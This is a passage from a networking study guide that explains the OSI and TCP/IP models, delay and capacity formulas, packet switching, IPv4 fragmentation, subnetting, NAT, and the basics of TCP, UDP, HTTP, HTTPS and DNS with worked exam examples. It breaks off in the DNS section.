# Networking and Cybersecurity Complete Guide

A reference document covering core networking concepts, protocols, hardware, cybersecurity, and cryptography, with interview questions and scenario-based questions.

---

# OSI Model

The OSI (Open Systems Interconnection) model is a 7-layer conceptual framework that standardizes how different network systems communicate.

#### Layer 7 - Application

Interfaces directly with end-user software. Protocols: HTTP, HTTPS, FTP, SMTP, DNS, DHCP.

#### Layer 6 - Presentation

Handles translation, encryption/decryption, and compression of data (e.g., SSL/TLS, JPEG, ASCII encoding).

#### Layer 5 - Session

Establishes, manages, and terminates sessions between two communicating hosts. Handles authentication and reconnection.

#### Layer 4 - Transport

Provides end-to-end communication, error recovery, and flow control. Protocols: TCP (reliable), UDP (fast, connectionless).

#### Layer 3 - Network

Handles logical addressing and routing of packets across networks. Protocols: IP, ICMP. Devices: Routers.

#### Layer 2 - Data Link

Handles physical addressing (MAC), framing, and error detection within the same network. Devices: Switches, Bridges. Sub-layers: LLC and MAC.

#### Layer 1 - Physical

Deals with the physical transmission of raw bits over a medium (cables, radio signals, connectors, voltages).

### Mnemonic

"Please Do Not Throw Sausage Pizza Away" (Physical, Data Link, Network, Transport, Session, Presentation, Application)

# TCP/IP Model

A more practical 4-layer model that the modern internet is actually built on.

#### Application Layer

Combines OSI's Application, Presentation, and Session layers. Protocols: HTTP, FTP, DNS, SMTP, Telnet, SSH.

#### Transport Layer

Same as OSI Layer 4. TCP and UDP operate here.

#### Internet Layer

Equivalent to OSI Layer 3. Handles addressing and routing (IP, ICMP, ARP).

#### Network Access (Link) Layer

Combines OSI Layers 1 and 2. Handles physical transmission and MAC addressing.

### OSI vs TCP/IP

| OSI | TCP/IP |
| --- | --- |
| 7 layers | 4 layers |
| Theoretical/reference model | Practical, implemented model |
| Strict layer separation | Layers combined |

# Principles of Layering

#### Why Layering

Networking is a complex problem, so it is broken into layers, each solving one problem. A layer uses the service of the layer below, offers a service to the layer above, and talks to its **peer** layer on the other machine using a **protocol**.

- **Service** is vertical (between adjacent layers on the same machine). **Protocol** is horizontal (between peer layers on different machines).
- Benefits: modularity, abstraction, easy replacement of one layer without touching the others, standardisation.
- Costs: header overhead at every layer, some duplicated functionality (for example error checking at both the link and transport layers), and extra processing.
- The TCP/IP model can also be drawn as a 5-layer hybrid: Application, Transport, Network, Link, Physical.

#### PDU and Delivery Scope of Each Layer

| OSI Layer | PDU (data unit) | Delivery scope |
| --- | --- | --- |
| 7 Application | Data / message | Application level |
| 6 Presentation | Data | Application level |
| 5 Session | Data | Application level |
| 4 Transport | Segment (TCP), datagram (UDP) | Process-to-process (end-to-end) |
| 3 Network | Packet / datagram | Host-to-host (source to destination) |
| 2 Data Link | Frame | Hop-to-hop (node-to-node) |
| 1 Physical | Bit | Raw bits on the medium |

#### Encapsulation

Application data, then TCP adds a header (20 to 60 B) to make a **segment**, then IP adds a header (20 to 60 B) to make a **datagram/packet**, then Ethernet adds a 14 B header and a 4 B trailer (FCS) to make a **frame**, then the frame is sent as **bits**. The receiver decapsulates in reverse order. **Only the data link layer adds a trailer.**

#### Addresses by Layer

| Layer | Address |
| --- | --- |
| Application | Domain name, URL, email address |
| Transport | Port number (16 bits) |
| Network | IP address (32 bits for IPv4) |
| Data link | MAC address (48 bits) |

The IP addresses stay the same from source to destination (except when NAT rewrites them). The MAC addresses change at every hop, because each router rewrites the link-layer header.

#### Devices, Collision Domains and Broadcast Domains

| Device | Layer | Collision domains | Broadcast domains |
| --- | --- | --- | --- |
| Repeater / hub | 1 | 1 (all ports share) | 1 |
| Bridge / L2 switch | 2 | One per port | 1 (VLANs split it) |
| Router | 3 | One per port | One per port |

#### Additional Port and Protocol Numbers (not listed elsewhere in this guide)

| Item | Number |
| --- | --- |
| FTP data connection | TCP 20 (control is 21) |
| TFTP | UDP 69 |
| BGP | TCP 179 |
| RIP | UDP 520 |
| OSPF | Runs directly over IP, protocol number 89 (no port) |
| ICMP, TCP, UDP | IP protocol numbers 1, 6, 17 |
| EtherType for IPv4 and ARP | 0x0800 and 0x0806 (ARP is carried directly inside the Ethernet frame) |

#### Layering Exam Traps

- **Hop-to-hop** means data link. **Host-to-host** means network. **Process-to-process** means transport.
- A switch does not modify MAC addresses. A router replaces the link-layer header at every hop.
- The IP checksum covers only the IP header. The TCP and UDP checksums cover header plus data plus a pseudo-header.
- Routing is a network-layer function. Congestion control is a transport-layer function (TCP). Flow control exists at both the link and transport layers.

# Bandwidth, Latency, and Throughput

#### Bandwidth

The maximum theoretical rate at which data can be transferred over a network connection, measured in bits per second (bps, Mbps, Gbps). Think of it as the width of a pipe.

#### Latency

The time delay between sending and receiving data, measured in milliseconds (ms). Caused by propagation delay, transmission delay, processing delay, and queuing delay.

#### Throughput

The actual amount of data successfully transferred over a connection in a given time. Always less than or equal to bandwidth due to overhead, congestion, and errors.

#### Jitter

Variation in latency over time, critical for real-time applications like VoIP and video calls.

### Quick Comparison

- Bandwidth = capacity of the pipe
- Throughput = actual water flowing through it
- Latency = how long it takes water to travel from one end to the other

# Delay Components and Performance Formulas

Nodal delay = processing + queuing + transmission + propagation.

#### The Four Delay Components

- **Transmission delay** Tt = L / B (packet length in bits divided by link bandwidth). The time to push all bits onto the link.
- **Propagation delay** Tp = d / v (distance divided by signal speed). Speed is about 2 x 10^8 m/s in copper and fibre, 3 x 10^8 m/s in vacuum or air. It does **not** depend on packet size or bandwidth.
- **Queuing delay** depends on traffic. With traffic intensity rho = (packet arrival rate x L) / B: rho near 0 gives almost no queue, rho near 1 gives huge delay, and rho above 1 means the queue grows without bound. For an M/M/1 queue the average time in system is 1 / (mu - lambda).
- **Processing delay** is header inspection and routing lookup, usually microseconds.

#### Additional Performance Metrics

- **Throughput of a path = the minimum link rate (the bottleneck)**. Transfer time of a file of F bits = F / throughput.
- **Goodput** is the useful application data rate, excluding headers and retransmissions.
- **Bandwidth-delay product (BDP)** = bandwidth x delay, the number of bits that fit in the link pipe. With RTT it gives the data that must be in flight to keep the link busy.
- **Utilisation** = useful transmission time / total time.
- **Nyquist (noiseless channel):** maximum bit rate = **2 x B x log2(L)** bps, with B = bandwidth in Hz and L = number of signal levels. Bit rate = baud rate x log2(L). Example: a 4 kHz channel with 8 levels gives 2 x 4000 x 3 = 24 kbps.
- **Shannon (noisy channel):** maximum bit rate = **B x log2(1 + SNR)** bps. SNR is a power ratio, and **SNR(dB) = 10 x log10(SNR)**. Example: 3 kHz and 30 dB gives SNR = 1000, so C = 3000 x log2(1001) ≈ 29.9 kbps.
- The actual limit is the **smaller** of the Nyquist and Shannon values. To reach the Shannon limit with Nyquist signalling, the needed levels are L = sqrt(1 + SNR).
- Doubling the bandwidth doubles Nyquist capacity but does not double Shannon capacity (SNR changes too). Each additional bit per symbol doubles the required number of levels.

#### Notation Used in Exam Problems

Tt = transmission delay, Tp = propagation delay, **a = Tp / Tt**, RTT = 2 x Tp (when queuing and processing are ignored). Link rates use decimal units (1 Kbps = 10^3 bps, 1 Mbps = 10^6 bps, 1 Gbps = 10^9 bps). Data sizes use KB = 2^10 bytes unless the question says otherwise.

#### Exam Traps

- Propagation delay does not change when you change packet size. Transmission delay does.
- Count links versus routers carefully: k links means k - 1 intermediate nodes.
- Throughput of a path is the **minimum** link rate, not the sum or average.
- Check whether a question uses 1 KB = 1000 or 1024 bytes and whether a rate is in bits or bytes per second.

# Packet Switching vs Circuit Switching

#### Circuit Switching

A dedicated communication path is established between sender and receiver for the entire session (e.g., traditional telephone networks). Resources are reserved even during idle time, guaranteeing consistent bandwidth but wasting capacity.

#### Packet Switching

Data is broken into packets, each routed independently and possibly via different paths, then reassembled at the destination. Used by the modern internet. More efficient use of bandwidth, but can suffer from variable latency and out-of-order delivery.

### Comparison

| Circuit Switching | Packet Switching |
| --- | --- |
| Dedicated path | Shared path, dynamic routing |
| Fixed bandwidth reserved | Bandwidth shared/used on demand |
| Low flexibility | High flexibility |
| Example: PSTN phone calls | Example: Internet, IP networks |

# Switching In Depth: Datagram, Virtual Circuit, Message Switching and Store-and-Forward Formulas

#### Circuit Switching Details

- **Three phases:** connection setup, data transfer, teardown.
- Resources (bandwidth, time slots) are reserved for the whole call, using **FDM or synchronous TDM**.
- No queuing and no store-and-forward during transfer, so delay is constant and data arrives in order. A call can be blocked (busy signal) if no capacity is free.
- Total time = setup time + Tt of the message + propagation delay (Tt is paid only once, since there is no store-and-forward).

#### Packet Switching Details

Packets share links on demand (**statistical multiplexing**). Each switch **stores the whole packet, then forwards** it (store-and-forward).

**Datagram (connectionless) packet switching**

- No setup. Every packet carries the full destination address and is routed independently.
- Packets can take different paths, so they may arrive out of order, duplicated or lost.
- Routers keep a forwarding table keyed by destination address. Survives link failures better because packets can be rerouted. Example: the IP network.

**Virtual circuit (connection-oriented) packet switching**

- A setup phase fixes the path and assigns a **VCI** (virtual circuit identifier) on each link. Packets carry only the short VCI, not the full address.
- Each switch has a VC table: (incoming port, incoming VCI) maps to (outgoing port, outgoing VCI). The VCI is **swapped at each hop**.
- Packets follow the same path, so they arrive in order. Resources can be reserved, which allows quality of service.
- If a switch on the path fails, the circuit breaks. Setup costs one RTT before data flows.
- **PVC** is set up manually and is permanent. **SVC** is set up on demand. Examples: ATM, Frame Relay, X.25, MPLS-like label switching.

**Message switching** is store-and-forward of the entire message, with no packetisation. It is the worst case for delay.

#### Circuit vs Datagram vs Virtual Circuit

| Feature | Circuit | Datagram | Virtual circuit |
| --- | --- | --- | --- |
| Setup phase | Yes | No | Yes |
| Path | Fixed, dedicated | Per packet | Fixed per connection |
| Address in packet | None (after setup) | Full destination address | Short VCI |
| Order | In order | May be out of order | In order |
| Resource use | Reserved, can waste | On demand | On demand or reserved |
| Congestion | Only at setup (busy signal) | Any time | Can be avoided at setup |
| Store-and-forward | No | Yes | Yes |

#### Store-and-Forward Formulas (very high yield)

Let a message of L bits cross **k links** (so k - 1 intermediate switches), each of rate B. Ignore propagation unless told otherwise.

- **Message switching** (one big packet): total time = k x L / B.
- **Packet switching**, message split into n packets of p bits each (L = n x p): the first packet needs k x p / B, and each of the other n - 1 packets finishes p / B later. So total time = (k + n - 1) x p / B.
- **With header h per packet:** each packet is (p + h) bits and n = L / p, so total time = (k + n - 1) x (p + h) / B, plus k x Tp if propagation counts.
- **Optimal data size per packet** (minimise the time above): p\_opt = sqrt( L x h / (k - 1) ).
- **Circuit switching:** setup time + L / B + total propagation.

**Worked example.** A 10^6-bit message crosses 3 links of 1 Mbps. Message switching takes 3 x 1 = 3 s. With packets of 10^4 bits (n = 100, ignore headers): (3 + 100 - 1) x 10^4 / 10^6 = 1.02 s. Packetisation gives pipelining.

**Worked example (circuit vs packet capacity).** A 1 Mbps link is shared by users who each need 100 Kbps when active and are active 10% of the time. Circuit switching supports 10 users. Packet switching can support many more (35 users gives probability about 0.0004 that more than 10 are active together), which is the benefit of statistical multiplexing.

#### Switching Exam Traps

- In circuit switching you pay Tt once (no store-and-forward). In packet switching you pay Tt at every hop for each packet.
- Datagram packets carry the full destination address. Virtual circuit packets carry only a VCI that changes hop by hop.

# IPv4

A 32-bit address, written in dotted decimal notation (e.g., 192.168.1.1), giving about 4.3 billion unique addresses.

#### Structure

Divided into Network portion and Host portion, determined by the subnet mask.

#### Address Classes

| Class | Range | Default Mask | Use |
| --- | --- | --- | --- |
| A | 1.0.0.0 - 126.255.255.255 | /8 | Large networks |
| B | 128.0.0.0 - 191.255.255.255 | /16 | Medium networks |
| C | 192.0.0.0 - 223.255.255.255 | /24 | Small networks |
| D | 224.0.0.0 - 239.255.255.255 | N/A | Multicast |
| E | 240.0.0.0 - 255.255.255.255 | N/A | Experimental |

#### Special Addresses

- 127.0.0.1 - Loopback
- 0.0.0.0 - Unspecified/default route
- 255.255.255.255 - Limited broadcast
- 169.254.x.x - APIPA (Automatic Private IP Addressing)

# IPv4 Header, Classful Details and Fragmentation

#### IPv4 Header Format

| Field | Size | Notes |
| --- | --- | --- |
| Version | 4 bits | 4 |
| IHL (header length) | 4 bits | Counted in **32-bit words**. Minimum 5 (20 B), maximum 15 (60 B) |
| Type of service / DSCP | 8 bits | Quality of service |
| Total length | 16 bits | Header + data in bytes, maximum 65,535 |
| Identification | 16 bits | Same for all fragments of one datagram |
| Flags | 3 bits | Reserved, **DF** (don't fragment), **MF** (more fragments) |
| Fragment offset | 13 bits | Position of the fragment's data, in **units of 8 bytes** |
| TTL | 8 bits | Decremented at every router, discard at 0 |
| Protocol | 8 bits | 1 ICMP, 6 TCP, 17 UDP, 89 OSPF |
| Header checksum | 16 bits | Header only, **recomputed at every router** because TTL changes |
| Source address | 32 bits |  |
| Destination address | 32 bits |  |
| Options | 0 to 40 B | Padded to a multiple of 4 B |

Maximum data in one datagram = 65,535 - 20 = 65,515 bytes.

#### Classful Addressing Details

| Class | First bits | First octet | Default mask | Hosts per network |
| --- | --- | --- | --- | --- |
| A | 0 | 0 to 127 (0 and 127 are reserved) | /8 | 2^24 - 2 |
| B | 10 | 128 to 191 | /16 | 2^16 - 2 |
| C | 110 | 192 to 223 | /24 | 2^8 - 2 = 254 |
| D (multicast) | 1110 | 224 to 239 | none | none |
| E (reserved) | 1111 | 240 to 255 | none | none |

**Hosts per network = 2^h - 2**, because the all-0 host part is the network address and the all-1 host part is the **directed broadcast** address. 255.255.255.255 is the limited broadcast and is never forwarded by a router.

#### Fragmentation

Each link has an **MTU** (the largest IP datagram it can carry, for example 1500 B for Ethernet). A datagram larger than the MTU is split into fragments.

Rules:

- Every fragment is a complete datagram with its own IP header (header copied, with length, offset, MF and checksum changed).
- **Data in each fragment except the last must be a multiple of 8 bytes**, because the offset is in 8-byte units. Maximum data per fragment = floor((MTU - header length) / 8) x 8.
- **Fragment offset = (byte position of the fragment's first data byte) / 8.**
- MF = 1 on every fragment except the last. DF = 1 forbids fragmentation: the router drops the datagram and sends an ICMP "fragmentation needed" message (used for **Path MTU Discovery**).
- **Reassembly happens only at the destination host**, never at routers. Fragments can be fragmented again on a smaller-MTU link.
- If any fragment is lost, the whole datagram is discarded after the reassembly timeout, and the sender must resend the entire datagram.

**Worked example 1.** A datagram of total length 4000 B (20 B header + 3980 B data) crosses a link with MTU 1500. Maximum data per fragment = floor(1480 / 8) x 8 = 1480. Number of fragments = ceil(3980 / 1480) = 3.

| Fragment | Data | Total length | Offset | MF |
| --- | --- | --- | --- | --- |
| 1 | 1480 | 1500 | 0 | 1 |
| 2 | 1480 | 1500 | 185 | 1 |
| 3 | 1020 | 1040 | 370 | 0 |

**Worked example 2 (re-fragmentation).** Fragment 2 above (1480 B data, offset 185, MF = 1) now meets a link with MTU 700. Maximum data per fragment = floor(680 / 8) x 8 = 680. So 1480 = 680 + 680 + 120. The new offsets are 185, 185 + 85 = 270 and 270 + 85 = 355. The MF bit is **1 on all three**, including the last piece, because the original fragment had MF = 1 (more data follows in fragment 3). Total lengths are 700, 700 and 140.

#### Supporting Protocol Details (ARP, DHCP, ICMP)

- **ARP:** the sender **broadcasts** an ARP request (who has IP X?) and the owner **unicasts** a reply. Results are cached with a timeout. ARP is carried directly in Ethernet frames (EtherType 0x0806).
- **DHCP:** the first message (Discover) is sent from 0.0.0.0 to the broadcast address 255.255.255.255, and the address is leased for a limited time.
- **ICMP types:** 0 echo reply, 8 echo request (ping), 3 destination unreachable, 11 time exceeded, 5 redirect. **Traceroute** sends packets with TTL = 1, 2, 3 and so on, and reads the time-exceeded replies from each router on the path. No ICMP error is sent about an ICMP error message.

#### IPv4 Exam Traps

- Fragment offsets are in **8-byte units**, and the data size of non-last fragments must be a multiple of 8.
- Fragment max data uses MTU **minus header** (20 B unless options are present).
- The last fragment of a re-fragmented fragment keeps **MF = 1** if the fragment it came from had MF = 1.
- Usable hosts are 2^h - 2. The network and broadcast addresses cannot be assigned.
- Fragments are reassembled only at the final destination.
- The IPv4 header checksum is recomputed at every router. TTL decrement is the reason.

# IPv6

A 128-bit address written in 8 groups of hexadecimal digits separated by colons (e.g., 2001:0db8:85a3:0000:0000:8a2e:0370:7334), designed to solve IPv4 exhaustion.

#### Key Features

- Massively larger address space (\~340 undecillion addresses)
- No need for NAT
- Built-in IPsec support
- Simplified header for faster routing
- Auto-configuration (SLAAC)
- No broadcast; uses multicast and anycast instead

#### Address Types

- Unicast: one-to-one
- Multicast: one-to-many
- Anycast: one-to-nearest

#### Shorthand Rules

Leading zeros in a group can be omitted, and one sequence of consecutive all-zero groups can be replaced with `::` (only once per address).

### IPv4 vs IPv6

| IPv4 | IPv6 |
| --- | --- |
| 32-bit | 128-bit |
| 8 (bits per octet) × 4 (octets) = 32 | 16 (bits per group) × 8 (groups) = 128 |
| Dotted decimal notation | Hexadecimal colon notation |
| NAT commonly required | NAT generally unnecessary |
| No native IPsec | IPsec built-in |

GATE additions: IPv6 has a fixed 40-byte header, no header checksum, and routers do not fragment packets (only the source host fragments, after Path MTU Discovery).

# Subnetting

Subnetting divides a large network into smaller, more manageable sub-networks (subnets) by borrowing bits from the host portion of an IP address.

#### Why Subnet

- Reduces broadcast traffic
- Improves security through segmentation
- Efficient IP address utilization
- Easier network management

#### Key Concepts

- **Subnet Mask**: Defines which bits represent the network vs the host (e.g., `255.255.255.0 = /24`).
- **CIDR Notation**: Shorthand like `/24`, `/26`, indicating the number of network bits.
- **Binary Subnetting**: Converting the subnet mask and IP to binary to calculate network address, broadcast address, and valid host range.

#### CIDR Maths

For IPv4:

- Total bits = **32**
- Network bits = **CIDR prefix**
- Host bits = **32 - CIDR prefix**

| Calculation | Formula | Example `/26` |
| --- | --- | --- |
| Network bits | CIDR prefix | `26` |
| Host bits | `32 - prefix` | `32 - 26 = 6` |
| Total IP addresses | `2^(host bits)` | `2^6 = 64` |
| Usable host addresses | `2^(host bits) - 2` | `64 - 2 = 62` |
| Network address | First IP in subnet | `192.168.1.0` |
| Broadcast address | Last IP in subnet | `192.168.1.63` |
| Usable host range | Network + 1 → Broadcast - 1 | `192.168.1.1 - 192.168.1.62` |

> **Note:** The `-2` accounts for the **network address** and **broadcast address**. This traditional calculation applies to normal IPv4 subnets such as `/24` through `/30`. `/31` and `/32` have special uses.

#### CIDR Quick Reference

| CIDR | Host Bits | Total IPs | Usable Hosts |
| --- | --: | --: | --: |
| `/16` | 16 | `2^16 = 65,536` | `65,534` |
| `/17` | 15 | `2^15 = 32,768` | `32,766` |
| `/18` | 14 | `2^14 = 16,384` | `16,382` |
| `/19` | 13 | `2^13 = 8,192` | `8,190` |
| `/20` | 12 | `2^12 = 4,096` | `4,094` |
| `/21` | 11 | `2^11 = 2,048` | `2,046` |
| `/22` | 10 | `2^10 = 1,024` | `1,022` |
| `/23` | 9 | `2^9 = 512` | `510` |
| `/24` | 8 | `2^8 = 256` | `254` |
| `/25` | 7 | `2^7 = 128` | `126` |
| `/26` | 6 | `2^6 = 64` | `62` |
| `/27` | 5 | `2^5 = 32` | `30` |
| `/28` | 4 | `2^4 = 16` | `14` |
| `/29` | 3 | `2^3 = 8` | `6` |
| `/30` | 2 | `2^2 = 4` | `2` |
| `/31` | 1 | `2^1 = 2` | Point-to-point\* |
| `/32` | 0 | `2^0 = 1` | Single address\* |

- `/31` is commonly used for point-to-point links, where both addresses can be used. `/32` represents a single IPv4 address.

#### Example

Given `192.168.1.0/26`:

**Step 1 — Find host bits**

```text
Host bits = 32 - 26
          = 6
```

**Step 2 — Calculate total IP addresses**

```text
Total IPs = 2^6
          = 64
```

**Step 3 — Calculate usable hosts**

```text
Usable hosts = 2^6 - 2
             = 64 - 2
             = 62
```

**Step 4 — Calculate subnet increment**

The subnet mask for `/26` is `255.255.255.192`.

```text
Increment = 256 - 192
          = 64
```

Therefore, the subnets are:

```text
192.168.1.0/26
192.168.1.64/26
192.168.1.128/26
192.168.1.192/26
```

For `192.168.1.0/26`:

```text
Network   = 192.168.1.0
First host = 192.168.1.1
Last host  = 192.168.1.62
Broadcast = 192.168.1.63
```

#### Formulae

| Requirement | Formula |
| --- | --- |
| IPv4 total bits | `32` |
| Host bits | `32 - CIDR prefix` |
| Network bits | `CIDR prefix` |
| Total IP addresses | `2^(host bits)` |
| Usable IPv4 hosts | `2^(host bits) - 2` |
| Subnet increment (block size) | `256 - subnet mask value in the interesting octet` |
| Number of subnets | `2^(borrowed bits)` |
| Borrowed bits | `New prefix - Original prefix` |
| Prefix needed for at least H hosts | host bits h = `ceil(log2(H + 2))`, prefix = `32 - h` |
| Borrowed bits for at least S subnets | `ceil(log2(S))` |
| Same subnet? | `(IP1 AND mask) == (IP2 AND mask)` |
| Directed broadcast of a subnet | `network address OR (NOT mask)` |

**Classful subnetting (old convention):** the all-zeros and all-ones subnets were excluded, so subnets = **2^n − 2**. With CIDR (and in modern questions) all 2^n are usable. Use 2^n unless the question says "classful" or "all-zeros/all-ones subnet not allowed".

**Example:** Class B network 172.16.0.0 must be split into at least 100 subnets. Borrowed bits = ceil(log2 100) = 7, so the new prefix is /23, the mask is 255.255.254.0, and each subnet has 2^9 − 2 = **510** hosts. A /16 holds 2^(20−16) = 16 subnets of /20. Hosts in 10.0.0.0/22 = 2^10 − 2 = 1022.

#### Number of Subnets Example

Given a `/24` network split into `/26`:

```text
Borrowed bits = 26 - 24
              = 2
```

```text
Number of subnets = 2^2
                  = 4
```

Each `/26` subnet contains:

```text
Host bits = 32 - 26
          = 6

Total IPs = 2^6
          = 64

Usable hosts = 64 - 2
             = 62
```

So:

| Original Network | New CIDR | Borrowed Bits | Number of Subnets | IPs per Subnet | Usable Hosts |
| --- | --: | --: | --: | --: | --: |
| `/24` | `/26` | `2` | `2^2 = 4` | `2^6 = 64` | `62` |

#### VLSM (Variable Length Subnet Masking)

Allows subnets of different sizes within the same network, optimizing address allocation instead of using one fixed mask everywhere.

For example, a `/24` network can be divided into `/26`, `/27`, and `/28` subnets depending on the number of hosts required.

# CIDR Aggregation, Longest Prefix Match and Packet Delivery

#### Network and Broadcast Address Rules

- **Network address = IP AND mask.** **Broadcast address = network address OR (NOT mask).**
- First usable = network + 1. Last usable = broadcast - 1.

*Example A.* 192.168.10.77/26. The mask is 255.255.255.192, block size 64, and 77 lies in 64 to 127. Network = 192.168.10.64, broadcast = 192.168.10.127, usable hosts 192.168.10.65 to .126 (62 hosts).

*Example B.* 172.16.35.130/20. The mask is 255.255.240.0. In the third octet 35 AND 240 = 32, so the network = 172.16.32.0 and the broadcast = 172.16.47.255. Usable hosts = 4094.

*Example C.* 192.168.5.130/27. The mask is 255.255.255.224 and the block size is 32. 130 lies in 128 to 159, so network = 192.168.5.128, broadcast = 192.168.5.159, usable range .129 to .158 (30 hosts).

#### VLSM Worked Allocation

From 200.100.50.0/24 allocate subnets needing 100, 50, 20 and 10 hosts. Allocate the largest first:

| Need | Prefix | Range |
| --- | --- | --- |
| 100 hosts | /25 (126) | 200.100.50.0 to .127 |
| 50 hosts | /26 (62) | 200.100.50.128 to .191 |
| 20 hosts | /27 (30) | 200.100.50.192 to .223 |
| 10 hosts | /28 (14) | 200.100.50.224 to .239 |

#### Route Aggregation (Supernetting)

Several contiguous blocks can be advertised as one prefix if (1) they are contiguous, (2) the number of blocks is a power of 2, and (3) the first address is divisible by the total aggregate size. Example: 200.1.0.0/24, 200.1.1.0/24, 200.1.2.0/24 and 200.1.3.0/24 aggregate to **200.1.0.0/22**. The blocks 200.1.1.0/24 to 200.1.4.0/24 do **not** aggregate into one /22, because 1 is not divisible by 4.

#### Forwarding Rule: Longest Prefix Match

A router compares the destination against every table entry (using each entry's mask) and picks the matching entry with the **longest prefix**. A default route 0.0.0.0/0 matches everything with length 0.

*Example.* Destination 135.46.57.14. Entry 135.46.56.0/22: mask 255.255.252.0, and 57 AND 252 = 56, so it matches. Entry 135.46.60.0/22: 57 AND 252 = 56, not 60, so it does not match. The first entry is the longest match and wins. Another example: with entries 10.0.0.0/8, 10.1.0.0/16 and 10.1.2.0/24, the address 10.1.2.77 matches all three and goes to the /24 entry, while 10.1.3.5 matches only the /8 and /16 entries and goes to the /16 entry.

#### Delivery Rule for a Host

The host ANDs the destination IP with its own mask. If the result equals its own network address, the destination is on the same subnet, so it uses ARP to find the destination's MAC. Otherwise it sends the frame to the **default gateway's MAC**, while the IP destination stays the final destination.

#### CIDR Exam Traps

- Always compute the block size from the mask, then find which block holds the address.
- Longest prefix match, not first match and not lowest metric, selects the route.

# Private vs Public IP Addresses

#### Private IP

Used within internal networks (LAN); not routable on the public internet.

Private ranges (RFC 1918):

- 10.0.0.0 - 10.255.255.255 (/8)
- 172.16.0.0 - 172.31.255.255 (/12)
- 192.168.0.0 - 192.168.255.255 (/16)

#### Public IP

Globally unique and routable on the internet, assigned by ISPs or regional internet registries (ARIN, RIPE, APNIC).

# NAT and PAT

#### NAT (Network Address Translation)

Translates private IP addresses to a public IP address (and vice versa) so internal devices can communicate with the internet using a shared public address.

**Types of NAT:**

- Static NAT: One-to-one fixed mapping
- Dynamic NAT: Maps private IPs to a pool of public IPs
- PAT (overload): Many-to-one mapping using port numbers

#### PAT (Port Address Translation)

A form of dynamic NAT that maps multiple private IP addresses to a single public IP address, differentiating sessions using unique source port numbers. Also called "NAT Overload." This is what most home routers use.

# NAT Operation in Detail

#### Translation Table

A NAT/PAT router keeps a translation table.

- **Outgoing packet:** the router replaces source (private IP, port) with (public IP, new unique port) and records the mapping, for example (10.0.0.5, 3345) to (203.0.113.9, 5001).
- **Incoming packet:** the router looks up the **destination port** in the table, replaces destination (public IP, port) with the original (private IP, port), and forwards it inside.
- The router also recomputes the **IP header checksum and the TCP/UDP checksum** (the latter covers addresses through the pseudo-header).
- The 16-bit port field allows about 60,000 simultaneous connections through one public address.
- If two inside hosts (10.0.0.2 and 10.0.0.3) both use source port 5000 to the same server, NAT gives each connection a different public source port (for example 5001 and 5002) and uses the destination port of the reply to map it back.

#### Problems with NAT

- A host behind NAT cannot receive unsolicited connections (needs static mapping or port forwarding).
- It breaks end-to-end addressing, and a router now modifies transport-layer data (a layer violation).
- It complicates peer-to-peer applications, IPsec, and protocols that embed IP addresses in the payload (such as FTP).
- The lasting fix is **IPv6** (128-bit addresses, so NAT is not needed).

# Protocols

A **network protocol** is a set of rules that defines how devices communicate and exchange data over a network. Protocols specify things such as **how data is formatted, addressed, transmitted, received, acknowledged, and secured**.

Different protocols operate at different layers of the networking stack and serve different purposes. For example, **TCP** provides reliable data delivery, **DNS** resolves domain names to IP addresses, **HTTP/HTTPS** transfers web content, and **ARP** maps IP addresses to MAC addresses on a local network.

#### TCP (Transmission Control Protocol)

TCP is a **connection-oriented and reliable transport-layer protocol**. It establishes a connection between two devices before transmitting application data and ensures that data arrives **reliably, in order, and without duplication**.

TCP achieves reliability using:

- **Sequence numbers** — identify the position of data in the byte stream.
- **Acknowledgments (ACKs)** — confirm that data was received.
- **Retransmission** — resends data if it is lost.
- **Checksum** — detects corrupted data.
- **Flow control** — prevents a sender from overwhelming the receiver.
- **Congestion control** — adjusts transmission speed based on network conditions.

**Three-Way Handshake:**

1. **SYN** — client requests a connection.
2. **SYN-ACK** — server acknowledges the request and responds.
3. **ACK** — client confirms; the connection is established.

**Four-Way Termination:**

1. **FIN** — one side requests to close its connection.
2. **ACK** — other side acknowledges.
3. **FIN** — other side closes its connection.
4. **ACK** — final acknowledgment.

**Common uses:**

- HTTP/HTTPS
- SSH
- FTP
- SMTP
- IMAP

TCP is preferred when **reliable and ordered delivery** is more important than minimum latency.

#### UDP (User Datagram Protocol)

UDP is a **connectionless transport-layer protocol**. Unlike TCP, it does not establish a connection or guarantee that packets will arrive.

UDP provides:

- No connection establishment
- No delivery guarantee
- No ordering guarantee
- No retransmission
- Low protocol overhead
- Low latency

The application sends **datagrams** without waiting for acknowledgments from the receiver.

Because UDP does not spend time establishing connections, acknowledging packets, or retransmitting lost data, it is useful for applications where **speed and low latency are more important than perfect delivery**.

**Common uses:**

- DNS
- DHCP
- VoIP
- Live video/audio streaming
- Online gaming

For example, losing one video frame during a live stream may be preferable to waiting for retransmission and causing additional delay.

#### TCP vs UDP

| TCP | UDP |
| --- | --- |
| Connection-oriented | Connectionless |
| Reliable delivery | No delivery guarantee |
| Ordered delivery | No ordering guarantee |
| Uses acknowledgments | No acknowledgments |
| Retransmits lost data | Does not retransmit |
| Higher overhead | Lower overhead |
| Generally higher latency | Generally lower latency |
| Flow and congestion control | No built-in flow/congestion control |
| Best when reliability matters | Best when speed/latency matters |

#### HTTP (Hypertext Transfer Protocol)

HTTP is an **application-layer protocol** used to transfer web resources between clients and servers.

A typical HTTP communication works like this:

```text
Client → HTTP Request → Web Server
Client ← HTTP Response ← Web Server
```

An HTTP request can contain:

- **Method** — such as `GET`, `POST`, `PUT`, or `DELETE`.
- **URL/path** — identifies the requested resource.
- **Headers** — provide additional information.
- **Body** — carries data when required.

The server responds with:

- **Status code** — such as `200`, `404`, or `500`.
- **Headers**
- **Response body**

**Common port:** `80`

HTTP itself does not provide encryption. For secure web communication, **HTTPS** is used.

**Common uses:**

- Websites
- Web APIs
- REST APIs
- Communication between web browsers and servers

#### HTTPS (HTTP Secure)

HTTPS is HTTP transmitted over **TLS (Transport Layer Security)**.

It provides:

- **Encryption** — protects data from being read in transit.
- **Authentication** — helps verify that the client is communicating with the intended server.
- **Integrity** — helps detect tampering with transmitted data.

**Common port:** `443`

A simplified connection looks like:

```text
Client
  ↓
TLS handshake
  ↓
Encrypted HTTP communication
  ↓
Web Server
```

HTTPS is used for websites, APIs, login pages, online banking, e-commerce, and other applications where data should be protected.

#### DNS (Domain Name System)

DNS translates **domain names into IP addresses** so that clients can locate servers.

For example:

```text
www.example.com
       ↓
DNS lookup
       ↓
93.184.216.34
```

Without DNS, users would generally need to remember IP addresses instead of domain names.

DNS commonly uses:

- **UDP port 53** for normal queries.
- **TCP port 53** for cases such as larger responses and DNS zone transfers.

Common DNS record types include:

| Record | Purpose |
| --- | --- |
